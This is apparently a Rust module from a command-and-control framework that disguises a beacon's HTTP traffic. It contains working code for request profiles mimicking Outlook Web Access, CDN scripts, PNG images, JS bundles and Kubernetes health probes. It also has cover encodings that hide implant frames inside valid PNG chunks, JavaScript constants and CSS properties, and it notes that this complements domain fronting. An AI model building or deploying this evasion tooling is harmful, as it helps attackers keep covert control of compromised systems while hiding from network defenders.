//! The HTTP traffic profile: what a beacon's requests look like on the wire.
//!
//! A beacon that posts `application/octet-stream` to `/api/v1/beacon` with a
//! `Mozilla/5.0` user agent is a beacon, and every network analyst has known
//! that since 2012.  The domain fronting this repository already has hides
//! *where* the request goes; it does nothing about *what it looks like*, and a
//! CDN that proxies a body nobody can explain is still a body nobody can
//! explain.
//!
//! A profile is the shape of the request written down once: the method, the
//! URI template, the headers, how the body is encoded, and where the session id
//! travels.  The server reads the same profile on its side, so a beacon built
//! with `--profile office365` and a server started with the same name agree
//! without either of them guessing.
//!
//! What this is, and what it is not
//! --------------------------------
//! It is **not** a Malleable C2 clone.  It has no expression language, no
//! per-request transforms, no `prepend`/`append` chains and no TLS
//! fingerprint manipulation -- those are a product on their own, and a half
//! implementation of them is worse than none because it *looks* like cover.
//!
//! What it does have is the part that carries most of the benefit and can be
//! verified: the request line, the header set and order, the content type, the
//! encoding of the body, and the placement of the session id.  A profile is
//! checked by the server before it uses it (`defense`/server side), so a
//! profile that would not parse is refused at start-up instead of silently
//! producing a beacon no server can read.
//!
//! The encoding is deliberately trivial and reversible: base64, hex, or none.
//! Anything cleverer is encryption with extra steps and the frame layer
//! already encrypts.
//!
//! A profile is data, not code
//! ---------------------------
//! The profile is a list of `key: value` lines, one per header, plus four
//! directives:
//!
//! ```text
//! method  GET
//! uri     /owa/service.svc?action=GetItem&id={sid}
//! type    text/plain; charset=utf-8
//! encode  base64
//! header  Accept: text/html,application/xhtml+xml
//! header  Accept-Language: en-US,en;q=0.9
//! ```
//!
//! `{sid}` is replaced by the session id; a URI without it puts the id after
//! the path the way the default channel does.  `{n}` is replaced by the length
//! of the body, for the servers that want it in the query string.
//!
//! Every profile is validated before use, and every failure names the line.

use std::collections::BTreeMap;

/// How the body travels.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Encoding {
    /// The frames, as they are.
    Raw,
    /// The frames, base64-encoded (the alphabet is standard, with padding).
    Base64,
    /// The frames, as lower-case hex.
    Hex,
    /// The frames inside a valid PNG: the bytes travel as hex in the
    /// `Comment` tEXt chunk of a 1x1 image, so the body is a picture to
    /// anything that only looks at the shape of it.
    Png,
    /// The frames inside a JavaScript bundle: hex in a string constant.
    Js,
    /// The frames inside a stylesheet: hex in a CSS custom property.
    Css,
}

impl Encoding {
    pub fn name(self) -> &'static str {
        match self {
            Encoding::Raw => "raw",
            Encoding::Base64 => "base64",
            Encoding::Hex => "hex",
            Encoding::Png => "png",
            Encoding::Js => "js",
            Encoding::Css => "css",
        }
    }

    pub fn parse(name: &str) -> Option<Encoding> {
        match name.trim().to_ascii_lowercase().as_str() {
            "raw" | "none" => Some(Encoding::Raw),
            "base64" | "b64" => Some(Encoding::Base64),
            "hex" => Some(Encoding::Hex),
            "png" => Some(Encoding::Png),
            "js" | "javascript" => Some(Encoding::Js),
            "css" | "stylesheet" => Some(Encoding::Css),
            _ => None,
        }
    }

    pub fn encode(self, body: &[u8]) -> Vec<u8> {
        match self {
            Encoding::Raw => body.to_vec(),
            Encoding::Base64 => base64_encode(body).into_bytes(),
            Encoding::Hex => hex_encode(body).into_bytes(),
            Encoding::Png => png_wrap(&hex_encode(body)),
            Encoding::Js => {
                let mut out = String::from("const _d = \"");
                out.push_str(&hex_encode(body));
                out.push_str("\";\n");
                out.into_bytes()
            }
            Encoding::Css => {
                let mut out = String::from(".a{--d:\"");
                out.push_str(&hex_encode(body));
                out.push_str("\"}\n");
                out.into_bytes()
            }
        }
    }

    pub fn decode(self, body: &[u8]) -> Result<Vec<u8>, String> {
        match self {
            Encoding::Raw => Ok(body.to_vec()),
            Encoding::Base64 => base64_decode(body),
            Encoding::Hex => hex_decode(body),
            Encoding::Png => png_unwrap(body),
            Encoding::Js => cover_unwrap(body, b"const _d = \"", b"\";"),
            Encoding::Css => cover_unwrap(body, b"--d:\"", b"\"}"),
        }
    }
}

/// Lower-case hex, the alphabet every cover body is written in.
fn hex_encode(body: &[u8]) -> String {
    let mut out = String::with_capacity(body.len() * 2);
    for byte in body {
        out.push(nibble(byte >> 4));
        out.push(nibble(byte & 0x0f));
    }
    out
}

/// The PNG signature every cover picture starts with.
const PNG_SIGNATURE: [u8; 8] = [0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a];

/// CRC-32 (IEEE) as PNG chunk checksums use it, computed bitwise: the
/// bodies are frame-sized, and a table would be 256 constants nobody can
/// check by eye.
fn crc32(data: &[u8]) -> u32 {
    let mut crc: u32 = 0xffff_ffff;
    for &byte in data {
        crc ^= byte as u32;
        for _ in 0..8 {
            crc = (crc >> 1) ^ (0xedb8_8320 & (0u32.wrapping_sub(crc & 1)));
        }
    }
    crc ^ 0xffff_ffff
}

/// One PNG chunk: length, type, data, CRC over type+data.
fn png_chunk(kind: &[u8; 4], data: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(data.len() + 12);
    out.extend_from_slice(&(data.len() as u32).to_be_bytes());
    out.extend_from_slice(kind);
    out.extend_from_slice(data);
    let mut over = Vec::with_capacity(data.len() + 4);
    over.extend_from_slice(kind);
    over.extend_from_slice(data);
    out.extend_from_slice(&crc32(&over).to_be_bytes());
    out
}

/// Wrap hex text in a 1x1 PNG: an IHDR, the payload in a `Comment` tEXt
/// chunk, and IEND.  Every chunk CRC is correct, so the body is a valid
/// picture to any parser, not merely one that starts with the signature.
fn png_wrap(hex: &str) -> Vec<u8> {
    let mut out = PNG_SIGNATURE.to_vec();
    let mut ihdr = Vec::with_capacity(13);
    ihdr.extend_from_slice(&1u32.to_be_bytes());
    ihdr.extend_from_slice(&1u32.to_be_bytes());
    ihdr.extend_from_slice(&[8, 2, 0, 0, 0]);
    out.extend_from_slice(&png_chunk(b"IHDR", &ihdr));
    let mut text = b"Comment\0".to_vec();
    text.extend_from_slice(hex.as_bytes());
    out.extend_from_slice(&png_chunk(b"tEXt", &text));
    out.extend_from_slice(&png_chunk(b"IEND", &[]));
    out
}

/// Read the `Comment` tEXt chunk back out of a PNG cover body.
///
/// The signature and every chunk CRC are checked: a body that is not a
/// picture is refused instead of being guessed at, because a wrong guess
/// here would hand the session layer bytes that were never sealed.
fn png_unwrap(body: &[u8]) -> Result<Vec<u8>, String> {
    if body.len() < PNG_SIGNATURE.len() || body[..8] != PNG_SIGNATURE {
        return Err("png cover: missing PNG signature".to_string());
    }
    let mut offset = 8usize;
    while offset + 8 <= body.len() {
        let len_bytes: [u8; 4] = body[offset..offset + 4].try_into().unwrap();
        let size = u32::from_be_bytes(len_bytes) as usize;
        let kind = &body[offset + 4..offset + 8];
        let start = offset + 8;
        let end = start
            .checked_add(size)
            .ok_or("png cover: chunk length overflow")?;
        if end + 4 > body.len() {
            return Err("png cover: truncated chunk".to_string());
        }
        let stored = u32::from_be_bytes(body[end..end + 4].try_into().unwrap());
        let mut over = Vec::with_capacity(4 + size);
        over.extend_from_slice(kind);
        over.extend_from_slice(&body[start..end]);
        if crc32(&over) != stored {
            return Err("png cover: chunk CRC mismatch".to_string());
        }
        if kind == b"tEXt".as_slice() {
            let data = &body[start..end];
            let nul = data
                .iter()
                .position(|b| *b == 0)
                .ok_or("png cover: tEXt without a keyword")?;
            if &data[..nul] != b"Comment".as_slice() {
                return Err("png cover: tEXt keyword is not Comment".to_string());
            }
            let value: Vec<u8> = data[nul + 1..]
                .iter()
                .copied()
                .filter(|b| !b.is_ascii_whitespace())
                .collect();
            return hex_decode(&value);
        }
        if kind == b"IEND".as_slice() {
            break;
        }
        offset = end + 4;
    }
    Err("png cover: no Comment chunk".to_string())
}

/// Read a JS/CSS cover body: the hex between two fixed markers.
fn cover_unwrap(body: &[u8], prefix: &[u8], suffix: &[u8]) -> Result<Vec<u8>, String> {
    let found = find_subslice(body, prefix)
        .ok_or("cover body: opening marker not found")?;
    let start = found + prefix.len();
    let rest = &body[start..];
    let end = find_subslice(rest, suffix)
        .ok_or("cover body: closing marker not found")?;
    let value: Vec<u8> = rest[..end]
        .iter()
        .copied()
        .filter(|b| !b.is_ascii_whitespace())
        .collect();
    hex_decode(&value)
}

/// The first offset of `needle` in `haystack`, or `None`.
fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || needle.len() > haystack.len() {
        return None;
    }
    haystack.windows(needle.len()).position(|w| w == needle)
}

fn nibble(value: u8) -> char {
    match value {
        0..=9 => (b'0' + value) as char,
        _ => (b'a' + (value - 10)) as char,
    }
}

/// The standard alphabet, with padding.  No line breaks: a body is one line.
fn base64_encode(body: &[u8]) -> String {
    const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((body.len() + 2) / 3 * 4);
    for chunk in body.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let triple = (b0 << 16) | (b1 << 8) | b2;
        out.push(ALPHABET[((triple >> 18) & 0x3f) as usize] as char);
        out.push(ALPHABET[((triple >> 12) & 0x3f) as usize] as char);
        if chunk.len() > 1 {
            out.push(ALPHABET[((triple >> 6) & 0x3f) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(ALPHABET[(triple & 0x3f) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

fn base64_decode(body: &[u8]) -> Result<Vec<u8>, String> {
    fn value(c: u8) -> Option<u32> {
        match c {
            b'A'..=b'Z' => Some((c - b'A') as u32),
            b'a'..=b'z' => Some((c - b'a') as u32 + 26),
            b'0'..=b'9' => Some((c - b'0') as u32 + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    }
    let clean: Vec<u8> = body
        .iter()
        .copied()
        .filter(|c| !c.is_ascii_whitespace())
        .collect();
    let mut out = Vec::with_capacity(clean.len() / 4 * 3);
    for (index, chunk) in clean.chunks(4).enumerate() {
        if chunk.len() < 4 {
            return Err(format!(
                "base64: block {} is shorter than four characters",
                index
            ));
        }
        let mut triple = 0u32;
        let mut pad = 0;
        for (position, byte) in chunk.iter().enumerate() {
            if *byte == b'=' {
                pad += 1;
                triple <<= 6;
                continue;
            }
            let value =
                value(*byte).ok_or_else(|| format!("base64: {byte:?} is not in the alphabet"))?;
            triple = (triple << 6) | value;
            let _ = position;
        }
        out.push((triple >> 16) as u8);
        if pad < 2 {
            out.push((triple >> 8) as u8);
        }
        if pad < 1 {
            out.push(triple as u8);
        }
    }
    Ok(out)
}

fn hex_decode(body: &[u8]) -> Result<Vec<u8>, String> {
    fn value(c: u8) -> Option<u8> {
        match c {
            b'0'..=b'9' => Some(c - b'0'),
            b'a'..=b'f' => Some(c - b'a' + 10),
            b'A'..=b'F' => Some(c - b'A' + 10),
            _ => None,
        }
    }
    if body.len() % 2 != 0 {
        return Err("hex: an odd number of characters".to_string());
    }
    let mut out = Vec::with_capacity(body.len() / 2);
    for (index, pair) in body.chunks(2).enumerate() {
        let high =
            value(pair[0]).ok_or_else(|| format!("hex: block {index} has a non-hex digit"))?;
        let low =
            value(pair[1]).ok_or_else(|| format!("hex: block {index} has a non-hex digit"))?;
        out.push((high << 4) | low);
    }
    Ok(out)
}

/// One HTTP profile.
///
/// The defaults are the stock channel: a POST to `/api/v1/beacon` with the
/// user agent the beacon has always sent.  A profile with no headers at all is
/// still valid and still sends `Host` and `Content-Length`, because those are
/// the HTTP protocol and not the disguise.
#[derive(Clone, Debug)]
pub struct Profile {
    pub name: String,
    pub method: String,
    pub uri: String,
    pub content_type: String,
    pub encoding: Encoding,
    /// Header name -> value, in the order the profile wrote them.  A
    /// BTreeMap would sort them, and the order is half of what makes one
    /// client's traffic look different from another's.
    pub headers: Vec<(String, String)>,
}

impl Default for Profile {
    fn default() -> Self {
        Profile {
            name: "stock".to_string(),
            method: "POST".to_string(),
            uri: "/api/v1/beacon".to_string(),
            content_type: "application/octet-stream".to_string(),
            encoding: Encoding::Raw,
            headers: vec![(
                "User-Agent".to_string(),
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64)".to_string(),
            )],
        }
    }
}

/// The reserved names a profile may not use as a header.
///
/// A profile that sets `Content-Length` decides how much of the body the server
/// reads, and one that sets `Host` competes with domain fronting.  Both are
/// the transport's to write, and a profile that overrides them is a profile
/// that breaks the protocol while looking valid.
const RESERVED: [&str; 3] = ["host", "content-length", "connection"];

/// The longest a single header value may be, before a profile is refused.
///
/// The bound is the same one the server enforces on a request line and a
/// header, so a beacon cannot be built with a profile the server would reject.
pub const MAX_HEADER: usize = 900;

impl Profile {
    /// Parse a profile, naming the line that is wrong.
    ///
    /// The parser is strict on purpose: an unknown directive is refused rather
    /// than ignored, because a typo in `encode` that silently leaves the body
    /// raw produces a beacon that talks to nobody and looks fine in the build.
    pub fn parse(name: &str, text: &str) -> Result<Profile, String> {
        let mut profile = Profile {
            name: name.to_string(),
            ..Default::default()
        };
        let mut seen_method = false;
        let mut seen_uri = false;
        for (number, raw) in text.lines().enumerate() {
            let line = raw.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            // Split at the first ':' or the first whitespace, whichever comes
            // first.  Splitting on ':' alone looks right and is wrong: in
            // `header Accept: text/html` the first colon is inside the value,
            // so the key would be "header Accept" and the profile the build
            // ships would be refused by the build that ships it.
            let cut = match (line.find(':'), line.find(char::is_whitespace)) {
                (Some(colon), Some(space)) => Some(colon.min(space)),
                (Some(colon), None) => Some(colon),
                (None, Some(space)) => Some(space),
                (None, None) => None,
            };
            let (key, value) = cut
                .map(|at| (line[..at].trim(), line[at + 1..].trim()))
                .ok_or_else(|| format!("line {}: {line:?} is not a directive", number + 1))?;
            if value.is_empty() {
                return Err(format!("line {}: {key:?} has no value", number + 1));
            }
            if key.eq_ignore_ascii_case("header") {
                let (header, header_value) = value
                    .split_once(':')
                    .ok_or_else(|| format!("line {}: the header has no colon", number + 1))?;
                let header = header.trim();
                let header_value = header_value.trim();
                if header.is_empty() {
                    return Err(format!("line {}: the header has no name", number + 1));
                }
                let lower = header.to_ascii_lowercase();
                if RESERVED.contains(&lower.as_str()) {
                    return Err(format!(
                        "line {}: {header:?} belongs to the transport and may not be set by a profile",
                        number + 1
                    ));
                }
                if header_value.len() > MAX_HEADER {
                    return Err(format!(
                        "line {}: the value is longer than {MAX_HEADER}",
                        number + 1
                    ));
                }
                if header_value.contains(['\r', '\n']) {
                    return Err(format!(
                        "line {}: a header value may not break the line",
                        number + 1
                    ));
                }
                // a repeated header replaces the earlier one: a profile that
                // says User-Agent twice means the last one
                profile
                    .headers
                    .retain(|(existing, _)| !existing.eq_ignore_ascii_case(header));
                profile
                    .headers
                    .push((header.to_string(), header_value.to_string()));
                continue;
            }
            match key.to_ascii_lowercase().as_str() {
                "method" => {
                    let method = value.to_ascii_uppercase();
                    if !matches!(method.as_str(), "GET" | "POST" | "PUT" | "PATCH") {
                        return Err(format!(
                            "line {}: {method:?} is not a method the channel can carry (GET, POST, PUT, PATCH)",
                            number + 1
                        ));
                    }
                    profile.method = method;
                    seen_method = true;
                }
                "uri" => {
                    if !value.starts_with('/') {
                        return Err(format!("line {}: the uri must start with /", number + 1));
                    }
                    if value.len() > MAX_HEADER {
                        return Err(format!(
                            "line {}: the uri is longer than {MAX_HEADER}",
                            number + 1
                        ));
                    }
                    profile.uri = value.to_string();
                    seen_uri = true;
                }
                "type" | "content-type" => profile.content_type = value.to_string(),
                "encode" => {
                    profile.encoding = Encoding::parse(value).ok_or_else(|| {
                        format!(
                            "line {}: {value:?} is not an encoding (raw, base64, hex, png, js, css)",
                            number + 1
                        )
                    })?;
                }
                other => {
                    return Err(format!(
                        "line {}: {other:?} is not a directive (method, uri, type, encode, header)",
                        number + 1
                    ))
                }
            }
        }
        let _ = (seen_method, seen_uri);
        if profile.method == "GET" && profile.encoding != Encoding::Raw {
            // a GET carries no body, so an encoding would describe bytes that
            // never travel: refuse it instead of silently sending nothing
            return Err(
                "a GET carries the frames in the query string, so encode must be raw".to_string(),
            );
        }
        Ok(profile)
    }

    /// The URI a request goes to, with the session id and the body size.
    ///
    /// `{sid}` and `{n}` are the only substitutions, and a URI that names
    /// neither gets the id appended after the path -- which is what the stock
    /// channel has always done, so an empty profile and no profile are the
    /// same beacon.
    pub fn target(&self, sid: Option<&str>, body_len: usize) -> String {
        let mut target = self.uri.replace("{n}", &body_len.to_string());
        match sid {
            Some(sid) if target.contains("{sid}") => target = target.replace("{sid}", sid),
            Some(sid) if !target.contains("{sid}") => {
                target = format!("{}/{}", target.trim_end_matches('/'), sid)
            }
            _ => {}
        }
        target
    }

    /// The whole request head, ready to be written before the body.
    pub fn head(&self, sid: Option<&str>, host: &str, body_len: usize) -> String {
        self.head_for(&self.target(sid, body_len), host, body_len)
    }

    /// The same head, for a target that has already been resolved.
    ///
    /// The channel resolves the target once (the substitutions are against the
    /// encoded body length) and then needs the head for exactly it.  Building
    /// the target twice is how the two drift apart -- and a request line and a
    /// `{sid}` in a header coming from two different substitutions is a
    /// session one of them does not know.
    pub fn head_for(&self, target: &str, host: &str, body_len: usize) -> String {
        let mut head = format!("{} {} HTTP/1.1\r\n", self.method, target);
        head.push_str(&format!("Host: {host}\r\n"));
        if self.method != "GET" {
            head.push_str(&format!("Content-Type: {}\r\n", self.content_type));
            head.push_str(&format!("Content-Length: {}\r\n", body_len));
        }
        for (name, value) in &self.headers {
            head.push_str(&format!("{name}: {value}\r\n"));
        }
        head.push_str("Connection: keep-alive\r\n\r\n");
        head
    }

    /// The profile as the directives it was parsed from.
    ///
    /// A build that ships with `--http-profile office365` stores *this*, not
    /// the name: the name is resolved once at build time, and the bytes that
    /// travel are then fixed by the build rather than by whichever version of
    /// the built-in list the beacon happens to run against.  It is also the
    /// text an operator pastes into the server's `http_profiles`, so the two
    /// sides are configured from one description instead of two.
    pub fn to_text(&self) -> String {
        let mut out = format!("method: {}\nuri: {}\n", self.method, self.uri);
        out.push_str(&format!("type: {}\n", self.content_type));
        out.push_str(&format!("encode: {}\n", self.encoding.name()));
        for (name, value) in &self.headers {
            out.push_str(&format!("header: {name}: {value}\n"));
        }
        out
    }

    /// A short description for the handshake metadata and the console.
    pub fn describe(&self) -> BTreeMap<String, String> {
        let mut out = BTreeMap::new();
        out.insert("name".to_string(), self.name.clone());
        out.insert("method".to_string(), self.method.clone());
        out.insert("uri".to_string(), self.uri.clone());
        out.insert("type".to_string(), self.content_type.clone());
        out.insert("encode".to_string(), self.encoding.name().to_string());
        out.insert("headers".to_string(), self.headers.len().to_string());
        out
    }
}

// ---------------------------------------------------------------------------
// The built-in profiles
// ---------------------------------------------------------------------------

/// The profiles every build carries, so a beacon and a server can agree on a
/// name without either side shipping a file.
///
/// Each one is a *shape*, not a claim that traffic to that service looks like
/// this today: a beacon that mimics Exchange is a beacon that mimics Exchange
/// the way it looked when the profile was written.  The point is that the
/// traffic is unremarkable at a glance, which is what a profile buys and an
/// analyst defeats by reading the body.
pub const BUILT_IN: [(&str, &str); 6] = [
    ("stock", ""),
    (
        "office365",
        "method POST\n\
         uri /owa/service.svc?action=GetItem&id={sid}\n\
         type text/plain; charset=utf-8\n\
         encode base64\n\
         header Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\n\
         header Accept-Language: en-US,en;q=0.9\n\
         header User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\n\
         header X-RequestId: {sid}\n\
         header X-ClientService-ClientTag: OWA\n",
    ),
    (
        "cdn",
        "method POST\n\
         uri /static/app.{n}.js\n\
         type application/x-www-form-urlencoded\n\
         encode hex\n\
         header User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15\n\
         header Accept: */*\n\
         header Accept-Encoding: gzip, deflate, br\n\
         header Referer: https://login.microsoftonline.com/\n",
    ),
    (
        "media",
        "method POST\n\
         uri /assets/logo.{n}.png?id={sid}\n\
         type image/png\n\
         encode png\n\
         header User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15\n\
         header Accept: image/png,image/*;q=0.8,*/*;q=0.5\n\
         header Referer: https://www.example.com/\n",
    ),
    (
        "bundle",
        "method POST\n\
         uri /static/bundle.{n}.js?id={sid}\n\
         type application/javascript\n\
         encode js\n\
         header User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\n\
         header Accept: */*\n\
         header Referer: https://www.example.com/\n",
    ),
    (
        "health",
        "method POST\n\
         uri /healthz\n\
         type application/json\n\
         encode raw\n\
         header User-Agent: kube-probe/1.28\n\
         header Accept: */*\n",
    ),
];

/// Look a profile up by name, from the built-ins or from text.
///
/// A name that is not built in is returned as an error naming the ones that
/// are, because "the profile is empty and nobody noticed" is the failure mode
/// this whole module exists to prevent.
pub fn resolve(name: &str, text: &str) -> Result<Profile, String> {
    if !text.trim().is_empty() {
        return Profile::parse(name, text);
    }
    let wanted = name.trim().to_ascii_lowercase();
    if wanted.is_empty() {
        return Ok(Profile::default());
    }
    for (built_in, body) in BUILT_IN {
        if built_in == wanted {
            return if body.is_empty() {
                Ok(Profile::default())
            } else {
                Profile::parse(built_in, body)
            };
        }
    }
    let known: Vec<&str> = BUILT_IN.iter().map(|(n, _)| *n).collect();
    Err(format!(
        "{name:?} is not a profile, and no profile text was given: the built-ins are {}",
        known.join(", ")
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_default_profile_is_the_stock_channel() {
        let profile = Profile::default();
        assert_eq!(profile.method, "POST");
        assert_eq!(profile.target(Some("abc"), 12), "/api/v1/beacon/abc");
        let head = profile.head(Some("abc"), "example.test", 12);
        assert!(head.starts_with("POST /api/v1/beacon/abc HTTP/1.1\r\n"));
        assert!(head.contains("Content-Length: 12\r\n"));
    }

    #[test]
    fn a_profile_puts_the_session_where_it_says() {
        let profile =
            Profile::parse("t", "method POST\nuri /x?action=Get&id={sid}&n={n}\n").unwrap();
        assert_eq!(
            profile.target(Some("sid-1"), 42),
            "/x?action=Get&id=sid-1&n=42"
        );
    }

    #[test]
    fn a_reserved_header_is_refused() {
        // Content-Length is the transport's: a profile that sets it decides how
        // much of the body the server reads
        let error = Profile::parse("t", "header Content-Length: 3\n").unwrap_err();
        assert!(error.contains("belongs to the transport"), "{error}");
    }

    #[test]
    fn a_typo_in_a_directive_is_refused_not_ignored() {
        let error = Profile::parse("t", "encodee base64\n").unwrap_err();
        assert!(error.contains("line 1"), "{error}");
    }

    #[test]
    fn a_get_cannot_carry_a_body_encoding() {
        let error = Profile::parse("t", "method GET\nencode base64\n").unwrap_err();
        assert!(error.contains("GET"), "{error}");
    }

    #[test]
    fn base64_round_trips_every_length() {
        for length in 0..40usize {
            let body: Vec<u8> = (0..length).map(|i| (i * 7) as u8).collect();
            let encoded = Encoding::Base64.encode(&body);
            let decoded = Encoding::Base64.decode(&encoded).expect("decodes");
            assert_eq!(decoded, body, "length {length}");
        }
    }

    #[test]
    fn hex_round_trips_and_refuses_a_half_byte() {
        let body = b"\x00\x01\xfe\xff".to_vec();
        let encoded = Encoding::Hex.encode(&body);
        assert_eq!(encoded, b"0001feff".to_vec());
        assert_eq!(Encoding::Hex.decode(&encoded).unwrap(), body);
        assert!(Encoding::Hex.decode(b"abc").is_err());
    }

    #[test]
    fn cover_bodies_round_trip() {
        // The cover encodings are the point of the media/bundle profiles:
        // the body has to stay a picture/script/stylesheet on the wire and
        // still hand the frames back byte for byte.
        for encoding in [Encoding::Png, Encoding::Js, Encoding::Css] {
            for length in 0..40usize {
                let body: Vec<u8> = (0..length).map(|i| (i * 11 + 3) as u8).collect();
                let encoded = encoding.encode(&body);
                let decoded = encoding.decode(&encoded).expect("decodes");
                assert_eq!(decoded, body, "{encoding:?} length {length}");
            }
        }
        let png = Encoding::Png.encode(b"\x89PNG");
        assert_eq!(&png[..8], &[0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a]);
        let js = Encoding::Js.encode(&[1, 2, 3]);
        let js_text = String::from_utf8_lossy(&js);
        assert!(js.starts_with(b"const _d = \""), "{js_text}");
        let css = Encoding::Css.encode(&[1, 2, 3]);
        let css_text = String::from_utf8_lossy(&css);
        assert!(css.starts_with(b".a{--d:\""), "{css_text}");
    }

    #[test]
    fn a_png_cover_with_a_bad_crc_is_refused() {
        let mut png = Encoding::Png.encode(b"payload");
        // byte 45 is inside the tEXt keyword (8 signature + 25 IHDR chunk
        // + 8 chunk header + the keyword): flipping it breaks that
        // chunk's CRC, which the decoder checks before it trusts anything
        png[45] ^= 0xff;
        let decoded = Encoding::Png.decode(&png);
        assert!(decoded.is_err(), "a tampered CRC has to be refused");
        assert!(Encoding::Png.decode(b"not a png").is_err());
    }

    #[test]
    fn cover_names_parse_and_a_get_still_refuses_them() {
        for name in ["png", "js", "javascript", "css", "stylesheet"] {
            assert!(Encoding::parse(name).is_some(), "{name}");
        }
        let error = Profile::parse("t", "method GET\nencode png\n").unwrap_err();
        assert!(error.contains("GET"), "{error}");
    }

    #[test]
    fn every_built_in_parses() {
        // The text has to be parsed, not resolved: `resolve(name, "")` returns
        // the *default* profile for the empty `stock` entry and never touches
        // the parser, so it passed while every shipped profile was refused by
        // it.  This test is why that is now the other way around.
        for (name, body) in BUILT_IN {
            let profile = Profile::parse(name, body).unwrap_or_else(|e| panic!("{name}: {e}"));
            assert_eq!(profile.name, name);
            assert!(profile.uri.starts_with('/'), "{name}: {}", profile.uri);
        }
    }

    #[test]
    fn a_header_line_keeps_its_colon() {
        // `header Accept: text/html` has the first colon inside the value. A
        // parser that splits there refuses every profile with a header, which
        // is every profile worth having.
        //
        // The parsed profile starts from the default, so the stock User-Agent
        // is there unless the profile names its own: a profile that says
        // nothing about the agent keeps the one every build sends, and a
        // profile that names one replaces it rather than adding to it.
        let profile = Profile::parse("t", "header Accept: text/html\nheader X-A: b\n").unwrap();
        let names: Vec<&str> = profile.headers.iter().map(|(n, _)| n.as_str()).collect();
        assert_eq!(names, ["User-Agent", "Accept", "X-A"], "{names:?}");
        assert_eq!(profile.headers[1].1, "text/html");

        let replaced = Profile::parse("t", "header User-Agent: custom/1.0\n").unwrap();
        let agents: Vec<&str> = replaced
            .headers
            .iter()
            .filter(|(n, _)| n == "User-Agent")
            .map(|(_, v)| v.as_str())
            .collect();
        assert_eq!(
            agents,
            ["custom/1.0"],
            "a repeated header replaces the earlier one"
        );
    }

    #[test]
    fn a_directive_may_be_written_three_ways() {
        for text in ["method: POST", "method POST", "method:POST"] {
            let profile = Profile::parse("t", text).unwrap();
            assert_eq!(profile.method, "POST", "{text}");
        }
    }

    #[test]
    fn an_unknown_name_lists_the_ones_that_exist() {
        let error = resolve("exchange", "").unwrap_err();
        assert!(error.contains("office365"), "{error}");
    }

    #[test]
    fn the_header_order_is_the_profile_order() {
        let profile = Profile::parse("t", "header Z-Last: 1\nheader A-First: 2\n").unwrap();
        let head = profile.head(None, "h", 0);
        let z = head.find("Z-Last").expect("z");
        let a = head.find("A-First").expect("a");
        assert!(z < a, "the profile's order has to survive: {head}");
    }
}
